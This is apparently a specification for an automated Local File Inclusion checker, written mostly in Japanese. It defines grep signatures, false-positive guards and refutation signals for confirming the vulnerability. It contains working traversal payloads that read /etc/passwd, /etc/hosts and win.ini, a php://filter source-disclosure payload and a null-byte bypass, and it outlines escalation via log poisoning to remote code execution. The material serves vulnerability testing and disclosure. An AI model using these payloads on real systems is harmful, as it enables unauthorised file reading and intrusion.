---
type: lfi
severity_cap: high
description: Local File Inclusion の機械的判定基準
---

# LFI Oracle

## 前提データ

```json
{
  "baseline": {
    "request": {"method": "GET", "url": "/view?file=article.md"},
    "response": {"status": 200, "body": "<h1>Article...</h1>"}
  },
  "unix_probes": [
    {
      "payload": "../../../../etc/passwd",
      "request": {"url": "/view?file=../../../../etc/passwd"},
      "response": {"status": 200, "body": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:..."}
    },
    {
      "payload": "../../../../etc/hosts",
      "response": {"body": "127.0.0.1 localhost\n::1 ip6-localhost"}
    }
  ],
  "windows_probes": [
    {
      "payload": "..\\..\\..\\windows\\win.ini",
      "response": {"body": "; for 16-bit app support\n[fonts]\n[extensions]..."}
    }
  ],
  "php_wrapper_probes": [
    {
      "payload": "php://filter/convert.base64-encode/resource=index.php",
      "response": {"body": "PD9waHAgLy8gaW5kZXgucGhw...=="}
    }
  ],
  "null_byte_probe": {
    "payload": "../../../../etc/passwd%00.md",
    "response": {"status": 200, "body": "root:x:0:0..."}
  }
}
```

## required_signals (OR: いずれか 1 つで confirmed)

### signal-a: unix_passwd_signature
- **evaluator**: `body_grep`
- **criterion**: `response.body` が以下のすべてにマッチ:
  - `/^root:x:0:0:/m`
  - AND `/daemon:x:1:1:/m` OR `/nobody:x:\d+:\d+:/m`
  - AND line count >= 3
- **false_positive_guards**:
  - baseline では当然マッチしない
  - body に HTML タグ (`<html>`, `<body>`) が含まれないこと (error page 内に貼ってあるだけではない)

### signal-b: unix_hosts_signature
- **evaluator**: `body_grep`
- **criterion**: `/^127\.0\.0\.1\s+localhost/m` AND `/^::1\s+(ip6-)?localhost/m`

### signal-c: windows_win_ini_signature
- **evaluator**: `body_grep`
- **criterion**: `/\[fonts\]/` AND `/\[extensions\]/` AND `/; for 16-bit app support/`

### signal-d: php_wrapper_base64_extraction
- **evaluator**: `body_grep` + post-processing
- **criterion**:
  - response.body が base64 として decode 可能 AND decode 結果に `<?php` または `#!/` (shebang) が含まれる
- **false_positive_guards**: decode 結果が 100 バイト以上あること (短い偶発的 base64 を排除)

## refutation_signals

### signal-r1: path_traversal_stripped
- **evaluator**: `body_grep`
- **criterion**: `unix_probes[0].response.body == baseline.response.body` OR `file not found`

### signal-r2: chroot_or_allowlist
- **evaluator**: `http_status`
- **criterion**: `400 Bad Request` AND body に `invalid path|outside directory|file not in allowlist`

### signal-r3: extension_enforced
- **evaluator**: `body_grep`
- **criterion**: 拡張子チェックが厳格 (`.md` 以外は弾かれる) かつ null byte, double extension でも通らない

## inconclusive_signals

### signal-i1: blind_lfi_candidate
- **criterion**: passwd payload で 500 error または空 body だが特定ファイル (`/etc/shadow` で 403) の差異あり
- **推奨 refine**: log poisoning (/var/log/apache2/access.log に payload 書き込み → include) や PHP filter chain

### signal-i2: partial_depth_control
- **criterion**: `../` の数を変えると挙動が変わる (深さ調整が必要)
- **推奨 refine**: depth を binary search (5, 7, 10 階層)

### signal-i3: absolute_path_only
- **criterion**: relative path はブロックされるが absolute path (`/etc/passwd`) は通る可能性
- **推奨 refine**: absolute path から試行

## PoC 生成ヒント

- payload の URL encode 表記
- response の先頭 200 bytes を抜粋 (全文を PoC に含めない、責任ある開示)
- chain への発展 (LFI → log poisoning → RCE) の path description
